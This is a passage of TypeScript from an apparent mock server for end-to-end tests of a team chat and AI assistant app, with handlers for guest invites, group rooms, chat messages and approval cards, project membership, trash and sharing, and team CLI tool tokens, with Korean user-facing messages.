    guestInviteLimit: (c) => {
      const used = this.users.filter((u) => u.role === 'guest' && u.status === 'active').length
      const staff = c.user.role === 'owner' || c.user.role === 'admin'
      const pending = this.guestCap === null ? 0 : this.openGuestLinks()
      const full = this.guestCap !== null && used + pending >= this.guestCap
      return { full, limit: this.guestCap, ...(full && pending && staff && this.guestCap !== null && used < this.guestCap ? { pending } : {}), ...(staff ? { used, seatsFull: this.seatsFull, manageUrl: 'https://plans.example.com/acme', answerTokens: this.answerTokens } : {}),
        ...(this.hostSignIn ? { guestAiUnavailable: 'host_sign_in' as const } : {}) }
    },
    updateGuestAi: (c) => {
      const u = this.users.find((x) => x.id === c.params.id) ?? fail('not_found', 404)
      const g = this.guests.get(u.id) ?? fail('conflict', 409)
      if (c.body.mode === 'team' && !this.credentials.some((x) => x.id === c.body.credentialId && !x.owner)) fail('validation', 400)
      g.ai = c.body
      return { ...u, ...this.guestDetail(u) }
    },
    convertGuest: (c) => {
      const u = this.users.find((x) => x.id === c.params.id) ?? fail('not_found', 404)
      if (u.role !== 'guest') fail('conflict', 409)
      if (this.seatsFull) throw new Fail('plan_limit', 409, 'Every seat is taken.', undefined, { reason: 'seat_limit' })
      // like the server: the guest AI and its limit end, and a removed guest is switched on with it
      u.role = 'member'
      u.status = 'active'
      this.guests.delete(u.id)
      return u
    },
    // POST /api/rooms (server/src/rooms/service.ts, short): a group chat of me and the people named (a name makes it a
    // private channel), as Create a channel makes one; other kinds stay with the specs' page.route
    createRoom: (c) => {
      if (c.body.kind !== 'group') fail('not_found', 404)
      const peers = (c.body.userIds as string[]).map((id) => this.users.find((u) => u.id === id && u.status === 'active') ?? fail('validation', 400, 'no such person')).map((u) => ({ id: u.id, name: u.name }))
      const name = (c.body.name as string | undefined)?.trim() || null
      // its one line: who made it with whom (the server's createGroup; a name given at creation writes no rename line)
      const author = { id: c.user.id, name: c.user.name }
      const events = [{ type: 'created', users: peers }]
      const room = Room.parse({ id: uuidv7(), kind: 'group', name, canRename: true, managerId: c.user.id, groupId: null, memberCount: peers.length + 1, peers: peers.slice(0, 4), lastSeq: events.length, unreadCount: 0, threadsUnread: 0, nextThreadId: null, mentioned: false, lastReadSeq: events.length, lastMessage: null, muted: false, createdAt: now(), activityAt: now() })
      this.rooms.push(room)
      this.roomMessages.set(room.id, events.map((event, i) => RoomMessage.parse({ id: uuidv7(), roomId: room.id, seq: i + 1, authorKind: 'user', author, askedBy: null, visibility: 'room', body: '', replyTo: null, mentions: [], files: [], createdAt: room.createdAt, editedAt: null, deletedAt: null, event })))
      return { status: 201, body: room }
    },
    listRoomMembers: (c) => {
      const room = this.rooms.find((r) => r.id === c.params.id) ?? fail('not_found', 404)
      return { items: [{ id: c.user.id, name: c.user.name }, ...room.peers].map((user) => ({ user, joinedAt: room.createdAt })) }
    },
    // "Save to team folder" (server/src/rooms/save-to-team.ts): this mock keeps no room files of its own (the specs answer
    // the room through page.route, test/e2e/rooms-mock.ts), so nothing is saved yet; a spec routes the plan and the save
    roomSavedFiles: (c) => {
      this.rooms.find((r) => r.id === c.params.id) ?? fail('not_found', 404)
      return { items: [] }
    },
    // "팀 파일" in a room's box (server/src/routes/rooms.ts attachRoomTeamFile, short): a team file I may read becomes my
    // upload in a room of POST /__test/rooms; the room's other people (its peers) who cannot open it are counted
    attachRoomTeamFile: (c) => {
      const room = this.rooms.find((r) => r.id === c.params.id) ?? fail('not_found', 404)
      const path: string = c.body.path
      const n = this.files.get(path)
      if (!n || n.type !== 'file' || this.access(path, c.user) === 'none') fail('not_found', 404)
      const name = path.slice(path.lastIndexOf('/') + 1)
      const mime = mimeOf(path) ?? 'application/octet-stream'
      const file = { id: uuidv7(), name, size: n!.data!.byteLength, mime, kind: mime.startsWith('image/') ? 'image' : 'document', thumb: false }
      return { status: 201, body: { file, unable: path.startsWith('users/') ? room.peers.length : 0 } }
    },
    // a thread in a room: its root and the replies sent here (a reply in it: sendRoomMessage with threadRootId)
    listRoomThread: (c) => {
      const list = this.roomMessages.get(c.params.id!) ?? []
      const root = list.find((x) => x.id === c.params.messageId && !x.threadRootId) ?? fail('not_found', 404)
      const items = list.filter((x) => x.threadRootId === root.id)
      const last = items.at(-1)
      return { root: items.length ? { ...root, thread: { replyCount: items.length, lastReplyAt: last!.createdAt, repliers: [...new Map(items.map((x) => [x.author?.id, x.author])).values()].filter((x): x is { id: string; name: string } => !!x).slice(0, 3), newReplies: false } } : root, items, nextCursor: null }
    },
    markRoomThreadRead: (c) => {
      const room = this.rooms.find((r) => r.id === c.params.id) ?? fail('not_found', 404)
      return { lastReadSeq: c.body.seq, room }
    },
    markRoomRead: (c) => {
      const room = this.rooms.find((r) => r.id === c.params.id) ?? fail('not_found', 404)
      Object.assign(room, { lastReadSeq: Math.max(room.lastReadSeq, c.body.seq), unreadCount: 0, mentioned: false })
      return { lastReadSeq: room.lastReadSeq, unreadCount: 0, mentioned: false }
    },
    listTurnRequests: (c) => ({ items: [...this.openAsks.values()].filter((r) => r.chatId === c.params.id) }),
    sendMessage: (c) => {
      const chat = this.chats.find((x) => x.id === c.params.id) ?? fail('not_found', 404)
      const dup = this.messages.find((m) => (m as Message & { cmid?: string }).cmid === c.body.clientMessageId)
      if (dup) fail('conflict', 409)
      this.guardEngine('sendMessage', c.user, c.body, chat)
      if (c.body.engine) chat.engine = c.body.engine
      if (c.body.model !== undefined) chat.model = c.body.model ?? null
      // like the server when the person's "block" usage limit is used up (refused before anything is queued)
      if (String(c.body.content).includes('over my limit')) fail('budget_exceeded', 429, '오늘 AI 사용 한도를 다 썼어요. 10월 22일 오전 12:00부터 다시 쓸 수 있어요.')
      // like a chat used while Safe operations 1A is on: it stays confidential (server/src/safe-ops/confidential.ts)
      if ((this.allConfidential || /confidential/i.test(String(c.body.content))) && !chat.confidential) {
        chat.confidential = true
        this.publish({ type: 'chat.updated', data: { chatId: chat.id, change: 'updated', chat } })
      }
      // like the server when an answer started a moment ago in another window (a card pressed there): the first send of
      // a "busy-once" message is turned away with the plain 409 (routes/chats.ts busyCheck turnInProgress)
      if (/^busy-once/.test(c.body.content) && !this.busyOnce.has(c.body.content)) {
        this.busyOnce.add(c.body.content)
        fail('conflict', 409, '이 채팅에서 답변이 아직 진행 중이에요. 끝나거나 중지한 뒤 보내 주세요.')
      }
      // like the server when the asker types while their own answer waits on a card inside its call (routes/chats.ts
      // busy + ChatRuntime.askerTyped): the send is refused (409; the app keeps it waiting and sends it once the answer
      // ended) and the card ends its wait unanswered, as a "no" (like Claude Code). Another person's message leaves it
      const inCall = [...this.inCallAsks].find(([tid, uid]) => uid === c.user.id && this.openAsks.get(tid)?.chatId === chat.id)
      if (inCall) {
        const r = this.pendingAsk.get(inCall[0])
        this.pendingAsk.delete(inCall[0])
        queueMicrotask(() => r?.(MOVED_ON))
        fail('conflict', 409, '이 채팅에서 답변이 아직 진행 중이에요. 끝나거나 중지한 뒤 보내 주세요.')
      }
      const parentId = c.body.parentId ?? this.activeLeaf.get(chat.id) ?? null
      const atts = (c.body.attachmentIds as string[]).map((id) => this.attachments.get(id)).filter(Boolean).map((a) => { const { data: _d, ...rest } = a!; return rest })
      const user = this.message({ chatId: chat.id, role: 'user', parentId, content: c.body.content, attachments: atts, author: { id: c.user.id, name: c.user.name } })
      ;(user as Message & { cmid?: string }).cmid = c.body.clientMessageId
      // a shared chat's quote (답장) and mentions (server: chat/people-messages.ts quotes)
      if (c.body.replyTo) { const q = this.quoteOf(chat.id, c.body.replyTo); if (!q) fail('not_found', 404); user.replyTo = q! }
      if (c.body.mentions?.length) user.mentions = c.body.mentions
      // a mention in a question to Trina: its notice opens /c/<chat>/m/<id> (server chat/message-notices.ts chatMessagePath)
      for (const uid of new Set((c.body.mentions ?? []) as string[])) if (uid !== c.user.id) this.note(uid, { kind: 'chat_mention', chatId: chat.id, peopleId: user.id, byId: c.user.id, question: true })
      if (/^fail-send/.test(c.body.content)) fail('internal', 500, 'send failed on purpose')
      // the person's own new message closes their waiting approval cards here as not done (server chat/runtime.ts
      // createTurn movedOnBy): the card goes, its step says so, the waiting mark goes
      for (const [tid, a] of [...this.openAsks]) {
        const later = (a as { later?: { stepId: string; userId: string } }).later
        if (a.chatId !== chat.id || !later || later.userId !== c.user.id) continue
        this.openAsks.delete(tid)
        this.publish({ type: 'turn.request.closed', data: { turnId: tid, requestId: a.request.requestId, reason: 'turn_ended' } })
        const asking = this.messages.find((m) => m.id === a.messageId)
        const st = asking?.steps.find((x) => x.id === later.stepId)
        if (asking && st) {
          const { waiting: _w, detail: _d, ...rest } = st
          const settled: Step = { ...rest, outcome: { end: 'moved_on' } }
          asking.steps = asking.steps.map((x) => (x.id === st.id ? settled : x))
          this.publish({ type: 'message.step', data: { chatId: chat.id, messageId: asking.id, step: settled } })
        }
        delete chat.waiting
        this.publish({ type: 'chat.updated', data: { chatId: chat.id, change: 'updated', chat } })
      }
      const assistant = this.startTurn(chat.id, c.user, c.body.content, user.id)
      return { status: 202, body: { userMessage: this.view(user), assistantMessage: this.view(assistant), turnId: assistant.turnId, queuePosition: this.queuePositions.get(chat.id) ?? 0, queueEpoch: this.epoch, queueRevision: this.queueRevision } }
    },
    stop: (c) => {
      const running = this.messages.find((m) => m.chatId === c.params.id && m.status === 'streaming')
      if (running?.turnId) this.stopped.add(running.turnId)
      return { stopped: !!running, turnId: running?.turnId ?? null }
    },
    regenerate: (c) => {
      const old = this.messages.find((m) => m.id === c.params.messageId) ?? fail('not_found', 404)
      const userMsg = this.messages.find((m) => m.id === old.parentId)!
      const chat = this.chats.find((x) => x.id === c.params.id) ?? fail('not_found', 404)
      this.guardEngine('regenerate', c.user, c.body, chat)
      if (c.body.engine) chat.engine = c.body.engine
      if (c.body.model !== undefined) chat.model = c.body.model ?? null
      const assistant = this.startTurn(c.params.id!, c.user, userMsg.content, userMsg.id)
      return { status: 202, body: { userMessage: null, assistantMessage: this.view(assistant), turnId: assistant.turnId, queuePosition: 0 } }
    },
    editMessage: (c) => {
      const old = this.messages.find((m) => m.id === c.params.messageId) ?? fail('not_found', 404)
      this.guardEngine('editMessage', c.user, c.body, this.chats.find((x) => x.id === old.chatId)!)
      const user = this.message({ chatId: old.chatId, role: 'user', parentId: old.parentId, content: c.body.content, author: { id: c.user.id, name: c.user.name } })
      const assistant = this.startTurn(old.chatId, c.user, c.body.content, user.id)
      return { status: 202, body: { userMessage: this.view(user), assistantMessage: this.view(assistant), turnId: assistant.turnId, queuePosition: 0 } }
    },
    selectBranch: (c) => {
      this.activeLeaf.set(c.params.id!, this.newestLeafUnder(c.body.messageId))
      return { items: this.path(c.params.id!), nextCursor: null }
    },
    // like server/src/chat/connect-service.ts finishCard: the open connect card of this turn, "connect" (no key here) or
    // "not now"; the waiting turn learns the outcome
    connectTurn: (c) => {
      const open = this.openAsks.get(c.params.id!)
      const r = this.pendingAsk.get(c.params.id!)
      if (!open || open.request.kind !== 'connect_service' || open.request.requestId !== c.body.requestId || !r) fail('conflict', 409, '이 카드는 이미 닫혔어요.')
      // a paste card: like the server, "Everyone" only for an owner or admin, read again here (403 otherwise)
      if (c.body.action === 'connect' && c.body.program?.who === 'everyone' && c.user.role !== 'owner' && c.user.role !== 'admin') fail('forbidden', 403, '팀 연결은 관리자만 추가할 수 있어요.')
      this.pendingAsk.delete(c.params.id!)
      if (c.body.action === 'skip') { r!({ outcome: 'skipped' }); return { state: 'skipped' as const } }
      r!({ outcome: 'connected' })
      return { state: 'connected' as const, integrationId: 'int-notion', status: 'connected' as const }
    },
    answerTurn: (c) => {
      const r = this.pendingAsk.get(c.params.id!)
      // like server/src/routes/chats.ts: answered already (another window) or closed
      if (!r) fail('conflict', 409, '이미 답했거나 시간이 지난 질문이에요.')
      this.pendingAsk.delete(c.params.id!)
      r!(c.body.kind === 'ask_user' ? c.body.answer : c.body.decision)
      return undefined
    },
    // like server/src/routes/chats.ts: the projects the caller reads; manage=1 also those they manage without reading
    listProjects: (c) => ({ items: this.projects.filter((p) => (c.user.role === 'guest' ? ((g) => !!g && this.guestPlacesOf(g).some((pl) => pl.id === p.id))(this.guests.get(c.user.id)) && this.projectSees(p, c.user) : this.projectSees(p, c.user)) || (c.query.manage === '1' && (this.projectManages(p, c.user) || this.projectWasMember(p, c.user)))).map((p) => this.projectOut(p, c.user)) }),
    // like server/src/routes/chats.ts (docs/DECISIONS.md "Projects live only in projects/"): a team project is a new
    // projects/<name> (a taken name gets "-2") with its people, a personal one users/<me>/projects/<name>. The app sends
    // no folder. A spec may still name one: that sets up a project as older builds made them on an existing folder (the
    // real server refuses it now: tests/security/r1-project-create.test.ts)
    createProject: (c) => {
      const team = c.body.scope !== 'personal'
      if (team && c.user.role === 'member' && this.settings.projectCreators === 'admins') fail('forbidden', 403, '이 팀에서는 관리자만 팀 프로젝트를 만들 수 있어요. 내 프로젝트로 만들어 주세요.', undefined, { reason: 'projects_admins_only' })
      let folderPath = c.body.folderPath as string | undefined
      if (folderPath === undefined) {
        const parent = team ? 'projects' : `users/${c.user.id}/projects`
        const base = c.body.slug ?? c.body.name
        let name = base
        for (let i = 2; this.files.has(`${parent}/${name}`) || this.projects.some((p) => p.folderPath === `${parent}/${name}`); i++) name = `${base}-${i}`
        folderPath = `${parent}/${name}`
        for (const d of [parent, folderPath]) if (!this.files.has(d)) this.files.set(d, { type: 'folder', mtime: now() })
        if (team) this.projectMembers.set(folderPath, { creator: c.user.id, participants: c.body.participants ?? [], version: 1 })
      }
      const p: Project = { id: uuidv7(), name: c.body.name, folderPath, instructions: c.body.instructions ?? '', createdBy: { id: c.user.id, name: c.user.name }, createdAt: now(), canEdit: true }
      this.projects.push(p)
      // a team project answers as the server's projectOut does (its audience, membersEditable), so the page after Create
      // shows its faces and Share at once
      return { status: 201, body: team && this.projectMembers.has(folderPath) ? this.sharedProjectOut(p, c.user) : p }
    },
    getProject: (c) => {
      const p = this.projects.find((x) => x.id === c.params.id)
      if (p && c.query.manage === '1' && this.projectWasMember(p, c.user)) return this.projectOut(p, c.user)
      return this.projectOut(this.projectFor(c, c.query.manage === '1'), c.user)
    },
    getProjectsUpdateNotice: (c) => ({ items: this.updateNoticeOf(c.user).map((p) => ({ id: p.id, name: p.name })) }),
    // "Add me to these": a member of each, as Add me saves it (its members told)
    joinProjectsUpdateNotice: (c) => {
      let joined = 0, skipped = 0
      for (const p of this.updateNoticeOf(c.user)) {
        const pm = this.projectMembers.get(p.folderPath)
        if (!pm) { skipped++; continue }
        const before = new Set(this.sharedAudience(p).map((u) => u.id))
        pm.participants = [...pm.participants, { subjectType: 'user', subjectId: c.user.id }]
        pm.version++
        for (const id of before) this.note(id, { kind: 'project_joined', joinerId: c.user.id, projectId: p.id })
        joined++
      }
      return { joined, skipped }
    },
    dismissProjectsUpdateNotice: (c) => { this.updateNoticeDismissed.add(c.user.id); return undefined },
    // a new name is management (also without reading it); its instructions and chat sharing are its contents
    updateProject: (c) => {
      const p = this.projectFor(c, true)
      const nameOnly = c.body.instructions === undefined && c.body.shareChats === undefined && c.body.folderPath === undefined
      if (!(nameOnly ? this.projectManages(p, c.user) : this.projectSees(p, c.user))) fail('forbidden', 403, '프로젝트 이름·지침 수정과 삭제는 만든 사람과 관리자만 할 수 있어요.')
      return Object.assign(p, c.body)
    },
    // a team project in projects/<name> goes to the trash with its folder first (it stays, inTrash, for the owner and
    // admins to restore or delete for good); a second DELETE, or any other project: for good (its folder's files too)
    deleteProject: (c) => {
      const p = this.projectFor(c, true)
      if (!this.projectManages(p, c.user)) fail('forbidden', 403, '프로젝트 이름·지침 수정과 삭제는 만든 사람과 관리자만 할 수 있어요.')
      const under = (k: string) => k === p.folderPath || k.startsWith(p.folderPath + '/')
      // 되돌리기 after "move to a new project" (server/src/routes/chats.ts stillEmpty): only my own personal project as it
      // was made, with its empty folder; otherwise 409 project_not_empty
      if (c.query.ifEmpty === '1' || c.query.ifEmpty === 'true') {
        const segs = p.folderPath.split('/')
        const empty = segs.length === 4 && segs[0] === 'users' && segs[1] === c.user.id && segs[2] === 'projects' && p.createdBy?.id === c.user.id && !p.instructions
          && !this.chats.some((x) => x.projectId === p.id) && ![...this.files.keys()].some((k) => k.startsWith(p.folderPath + '/'))
        if (!empty) fail('conflict', 409, '이 프로젝트에 대화나 파일이 생겨서 그대로 두었어요.', undefined, { reason: 'project_not_empty' })
        this.projects = this.projects.filter((x) => x.id !== p.id)
        this.files.delete(p.folderPath)
        return undefined
      }
      if (this.projectMembers.has(p.folderPath) && !p.inTrash) {
        this.trashedProjects.set(p.id, [...this.files.entries()].filter(([k]) => under(k)))
        this.trashMeta.set(p.id, { by: { id: c.user.id, name: c.user.name }, at: now(), trashId: uuidv7() })
        for (const k of [...this.files.keys()]) if (under(k)) this.files.delete(k)
        p.inTrash = true
        return undefined
      }
      if (p.inTrash) {
        this.trashedProjects.delete(p.id)
        this.projectMembers.delete(p.folderPath)
      }
      this.projects = this.projects.filter((x) => x.id !== c.params.id)
      return undefined
    },
    // its folder back from the trash, with its members (the owner and admins); purged meanwhile: 409
    restoreProject: (c) => {
      const found = this.projects.find((x) => x.id === c.params.id)
      const p = found && this.projectWasMember(found, c.user) ? found : this.projectFor(c, true)
      if (!(c.user.role !== 'member' || p.createdBy?.id === c.user.id) || p.folderPath.startsWith('users/')) fail('forbidden', 403, '프로젝트 이름·지침 수정과 삭제는 만든 사람과 관리자만 할 수 있어요.')
      const kept = this.trashedProjects.get(p.id)
      if (!p.inTrash || !kept) fail('conflict', 409, CHAT_TEXT.projectRestoreGone[c.user.locale as Locale] ?? CHAT_TEXT.projectRestoreGone.ko, undefined, { reason: 'project_folder_purged' })
      for (const [k, n] of kept!) this.files.set(k, n)
      this.trashedProjects.delete(p.id)
      p.inTrash = false
      // like admin/guests.ts returnGuestsWithPlace: its guests the trash switched off come back with it
      for (const [id, g] of this.guests) {
        if (!this.guestPlacesOf(g).some((pl) => pl.kind === 'project' && pl.id === p.id) || g.out !== 'trashed') continue
        const u = this.users.find((x) => x.id === id)
        if (u) u.status = 'active'
        delete g.out
      }
      return this.sharedProjectOut(p, c.user)
    },
    getProjectAccess: (c) => this.projectAccessOf(this.projectToEdit(c), c.user),
    // like server/src/chat/project-leave.ts: a member leaves; through a group, an exception of their own; the creator
    // too (the project forgets its creator); never the last one; their private chats there become their own chats
    leaveProject: (c) => {
      const p = this.projectFor(c, false)
      const loc = c.user.locale as Locale
      if (p.folderPath.startsWith('users/')) fail('conflict', 409, CHAT_TEXT.projectLeavePersonal[loc] ?? CHAT_TEXT.projectLeavePersonal.ko, undefined, { reason: 'project_personal' })
      const pm = this.projectMembers.get(p.folderPath) ?? fail('conflict', 409, CHAT_TEXT.projectLeaveNotHere[loc] ?? CHAT_TEXT.projectLeaveNotHere.ko, undefined, { reason: 'project_not_leavable' })
      if (!this.sharedAudience(p).some((u) => u.id !== c.user.id)) fail('conflict', 409, CHAT_TEXT.projectLeaveLast[loc] ?? CHAT_TEXT.projectLeaveLast.ko, undefined, { reason: 'project_last_member' })
      pm!.participants = pm!.participants.filter((x) => !(x.subjectType === 'user' && x.subjectId === c.user.id))
      if (pm!.creator === c.user.id) { pm!.creator = ''; p.createdBy = null }
      pm!.left = [...(pm!.left ?? []).filter((id) => id !== c.user.id), c.user.id]
      pm!.version++
      this.formerMembers.set(`${p.id}:${c.user.id}`, p.name)
      const mine = this.chats.filter((x) => x.projectId === p.id && !this.sharedChats.has(x.id) && (this.chatOwners.get(x.id) ?? c.user.id) === c.user.id)
      for (const x of mine) x.projectId = null
      return { movedChats: mine.length }
    },
    // like server/src/routes/chats.ts getProjectPeople: its members and whoever manages it; the groups for the latter
    getProjectPeople: (c) => {
      const p = this.projectFor(c, true)
      if (p.folderPath.startsWith('users/')) fail('conflict', 409, '개인 프로젝트의 채팅은 공유할 수 없어요.', undefined, { reason: 'project_personal' })
      if (!/^projects\/[^/]+$/i.test(p.folderPath)) fail('conflict', 409, '이 프로젝트는 프로젝트 폴더 밖에서 만들어져서 멤버 목록이 없어요.', undefined, { reason: 'project_legacy' })
      const creator = p.createdBy?.id
      const people = this.sharedAudience(p).map((u) => ({ id: u.id, name: u.name, ...(u.id === creator ? { creator: true as const } : {}), ...(u.role === 'guest' ? { guest: true as const } : {}) }))
        .sort((a, b) => Number(!!b.creator) - Number(!!a.creator) || a.name.localeCompare(b.name))
      if (!this.projectManages(p, c.user)) return { people }
      const pm = this.projectMembers.get(p.folderPath)
      const ids = new Set(people.map((x) => x.id))
      const groupIds = [...new Set([...(pm?.participants ?? []), ...(pm?.others ?? []).filter((r) => r.path === p.folderPath && r.access !== 'none')].filter((x) => x.subjectType === 'group' && x.subjectId).map((x) => x.subjectId!))]
      const groups = groupIds.flatMap((id) => {
        const g = this.groups.find((x) => x.id === id)
        return g ? [{ id, name: g.name, people: people.filter((x) => this.users.find((u) => u.id === x.id)?.groupIds.includes(id) && ids.has(x.id)).map((x) => x.id) }] : []
      }).sort((a, b) => a.name.localeCompare(b.name))
      return { people, groups }
    },
    // like server/src/chat/project-access.ts previewAccess: members only (docs/DECISIONS.md "Project contents only for
    // members"): a new project counts the caller and the people chosen, for everyone; an existing one its members after
    // the change (`removeRules`: other settings of its folder taken out). Asked by someone who manages it without reading
    // it: nothing of what is in it is counted (contentsHidden)
    previewProjectAccess: (c) => {
      const after = (members: { creator: string; participants: { subjectType: string; subjectId: string }[] }, others: { subjectType: string; subjectId: string | null; access: string }[] = []) =>
        this.users.filter((u) => u.status === 'active' && (u.id === members.creator || members.participants.some((x) => (x.subjectType === 'user' ? x.subjectId === u.id : u.groupIds.includes(x.subjectId))) || others.some((r) => r.access !== 'none' && this.ruleNames(r, u))))
      if (!c.body.projectId) {
        const n = after({ creator: c.user.id, participants: c.body.participants }).length
        return { people: n, added: 0, removed: 0, files: 0, othersFiles: 0, sharedChats: 0, skills: 0, ...(c.user.role !== 'member' ? { split: { direct: n, byRole: 0 } } : {}) }
      }
      const p = this.projectToEdit({ ...c, params: { id: c.body.projectId } })
      const pm = this.projectMembers.get(p.folderPath) ?? fail('conflict', 409, '이 프로젝트를 볼 수 있는 사람은 관리자 › 폴더 권한에서 바꿔요.', undefined, { reason: 'project_not_editable' })
      const own = (pm.others ?? []).filter((r) => r.path === p.folderPath)
      const removing = this.removedRules(pm, p, c.body.removeRules)
      const before = new Set(this.sharedAudience(p).map((u) => u.id))
      const next = after({ creator: pm.creator, participants: c.body.participants }, own.filter((r) => !removing.includes(r)))
      const added = next.filter((u) => !before.has(u.id)).length
      const lost = [...before].filter((id) => !next.some((u) => u.id === id))
      const removed = lost.length
      // who loses it, by name: three, sorted (the confirm adds "and N more")
      const names = lost.flatMap((id) => this.users.find((u) => u.id === id)?.name ?? []).sort((a, b) => a.localeCompare(b)).slice(0, 3)
      const split = { ...(c.user.role !== 'member' ? { split: { direct: next.length, byRole: 0 } } : {}), ...(names.length ? { removedNames: names } : {}) }
      const hidden = !this.projectSees(p, c.user)
      if (!added || hidden) return { people: next.length, added, removed, files: 0, othersFiles: 0, sharedChats: 0, skills: 0, ...split, ...(hidden ? { contentsHidden: true } : {}) }
      const under = [...this.files.entries()].filter(([k, v]) => v.type === 'file' && k.startsWith(p.folderPath + '/'))
      const files = under.filter(([k]) => !k.startsWith(`${p.folderPath}/skills/`)).length
      const skillNames = under.filter(([k]) => k.startsWith(`${p.folderPath}/skills/`) && /^[^/]+\/SKILL\.md$/.test(k.slice(p.folderPath.length + 8))).map(([k]) => k.slice(p.folderPath.length + 8).split('/')[0]!).sort()
      const skills = skillNames.length
      const sharedChats = this.chats.filter((x) => x.projectId === p.id && !x.deletedAt && this.sharedChats.has(x.id)).length
      return { people: next.length, added, removed, files, othersFiles: files, sharedChats, skills, skillNames: skillNames.slice(0, 10), ...split, ...(this.widening?.length ? { hiddenAnswers: this.widening.length } : {}) }
    },
    // the widening list (chat/widening.ts): whoever may change the members (projectToEdit); POST /__test/widening's items,
    // 20 a page (the cursor: where the next page starts)
    wideningAnswers: (c) => {
      const p = this.projectToEdit({ ...c, params: { id: c.body.target.projectId } })
      void p
      const all = this.widening ?? []
      const at = c.body.cursor ? Number(c.body.cursor) : 0
      const n = c.body.limit ?? 20
      return { total: all.length, totalCapped: false, items: all.slice(at, at + n), nextCursor: at + n < all.length ? String(at + n) : null }
    },
    putProjectParticipants: (c) => {
      const p = this.projectToEdit(c)
      const pm = this.projectMembers.get(p.folderPath) ?? fail('conflict', 409, '이 프로젝트를 볼 수 있는 사람은 관리자 › 폴더 권한에서 바꿔요.', undefined, { reason: 'project_not_editable' })
      if (c.body.expectedHash !== `v${pm.version}`) fail('conflict', 409, '그사이 누군가 이 프로젝트를 볼 수 있는 사람을 바꿨어요. 바뀐 내용을 확인한 뒤 다시 저장해 주세요.', undefined, { reason: 'rules_changed' })
      const removing = this.removedRules(pm, p, c.body.removeRules)
      const before = new Set(this.sharedAudience(p).map((u) => u.id))
      pm.participants = (c.body.participants as { subjectType: 'group' | 'user'; subjectId: string }[]).filter((x) => !(x.subjectType === 'user' && x.subjectId === pm.creator))
      // a leaver named again comes back; nothing else brings them back (server/src/chat/project-access.ts)
      if (pm.left) pm.left = pm.left.filter((id) => !pm.participants.some((x) => x.subjectType === 'user' && x.subjectId === id))
      if (removing.length) pm.others = (pm.others ?? []).filter((r) => !removing.includes(r))
      pm.version++
      // who stopped seeing it, and who is back (chat/project-joins.ts member_lost / member_gained)
      const now = new Set(this.sharedAudience(p).map((u) => u.id))
      for (const id of before) if (!now.has(id)) this.formerMembers.set(`${p.id}:${id}`, p.name)
      for (const id of now) this.formerMembers.delete(`${p.id}:${id}`)
      // an owner or admin who starts to see it: its members are told (a stored notice; chat/project-joins.ts)
      for (const u of this.sharedAudience(p)) if (!before.has(u.id) && u.role !== 'member') for (const id of before) this.note(id, { kind: 'project_joined', joinerId: u.id, projectId: p.id })
      return this.projectAccessOf(p, c.user)
    },
    // a personal project becomes a team project: a new projects/<name> with the participants, its files copied there
    shareProject: (c) => {
      const p = this.projects.find((x) => x.id === c.params.id) ?? fail('not_found', 404)
      if (!p.folderPath.startsWith(`users/${c.user.id}/`)) fail('validation', 400, '팀 폴더로 복사해 공유하는 것은 내 프로젝트만 할 수 있어요.', { 'params.id': 'not a personal project' })
      const people = this.users.filter((u) => u.status === 'active' && (u.role !== 'member' || (c.body.participants ?? []).some((x: { subjectType: string; subjectId: string }) => (x.subjectType === 'user' ? x.subjectId === u.id : u.groupIds.includes(x.subjectId))))).filter((u) => u.id !== c.user.id)
      // (a member's dry run leaves the owner and admins out, as the server's)
      if (c.body.dryRun) return c.user.role === 'member' ? { viewersAdded: people.filter((u) => (c.body.participants ?? []).some((x: { subjectType: string; subjectId: string }) => (x.subjectType === 'user' ? x.subjectId === u.id : u.groupIds.includes(x.subjectId)))).length, adminsApart: true } : { viewersAdded: people.length }
      // its skills/ holds skills: copied into projects/<name> they switch on there, asked first (server/src/skills/switch-on.ts)
      const skills = [...this.files.keys()].filter((k) => k.startsWith(`${p.folderPath}/skills/`)).map((k) => /^skills\/([^/]+)\/SKILL\.md$/.exec(k.slice(p.folderPath.length + 1))?.[1]).filter((x): x is string => !!x).sort()
      if (skills.length && !c.body.skillsOk) fail('conflict', 409, `이 폴더의 스킬 ${skills.length}개가 이 프로젝트 채팅에서 켜져요: ${skills.join(', ')}`, undefined, { reason: 'project_skills_on', skills: skills.join('\n'), count: skills.length })
      let name = p.name
      for (let i = 2; this.files.has(`projects/${name}`); i++) name = `${p.name}-${i}`
      const to = `projects/${name}`
      for (const d of ['projects', to]) if (!this.files.has(d)) this.files.set(d, { type: 'folder', mtime: now() })
      for (const [k, v] of [...this.files.entries()]) if (k.startsWith(p.folderPath + '/')) this.files.set(to + k.slice(p.folderPath.length), { ...v })
      this.projectMembers.set(to, { creator: c.user.id, participants: c.body.participants ?? [], version: 1 })
      p.folderPath = to
      // the project as the server answers it (routes/chats.ts projectOut): its audience counted, as GET reads it
      return this.sharedProjectOut(p, c.user)
    },
    // the team setting (Team settings › Dev environment): like server/src/routes/dev-env.ts, turning on needs the
    // current warning accepted
    devEnvTeam: () => this.devEnvTeamView(),
    // the team's CLI tools (server/src/routes/team-cli.ts): the token is opened like the server's, never kept
    myTeamCliTools: (c) => ({ items: this.teamCli.unavailable ? [] : this.teamCli.tools.filter((x) => x.state === 'ready' && (x.access.everyone || x.access.users.includes(c.user.id) || x.access.groups.some((g) => c.user.groupIds.includes(g))))
      .map((x) => ({ id: x.id, name: x.name, vendor: x.vendor, addedBy: x.addedBy?.name ?? null })) }),
    teamCliTools: () => ({ unavailable: this.teamCli.unavailable, catalog: MockServer.teamCliCatalog, tools: this.teamCli.tools }),
    addTeamCliTool: async (c) => {
      if (this.teamCli.unavailable) fail('unavailable', 503, undefined, undefined, { reason: 'unavailable', why: this.teamCli.unavailable })
      if (this.teamCli.tools.some((x) => x.id === c.body.tool)) fail('conflict', 409, undefined, undefined, { reason: 'exists' })
      const token = (await this.sealer.unseal(c.body.token, 'integration.secret').catch(() => fail('validation', 400))).trim()
      if (!token || /[\r\n]/.test(token)) fail('validation', 400, undefined, undefined, { reason: 'token_line' })
      const x = this.teamCliTool(c.body.tool, { id: c.user.id, name: c.user.name }, { state: 'installing', access: c.body.access ?? { everyone: true, groups: [], users: [] }, plain: c.body.plain ?? {} })
      this.teamCli.tools.push(x)
      return x
    },
    installTeamCliTool: (c) => { const x = this.teamCliOf(c.params.tool); x.state = 'installing'; x.error = null; return x },
    replaceTeamCliToken: async (c) => {
      this.teamCliOf(c.params.tool)
      const token = (await this.sealer.unseal(c.body.token, 'integration.secret').catch(() => fail('validation', 400))).trim()
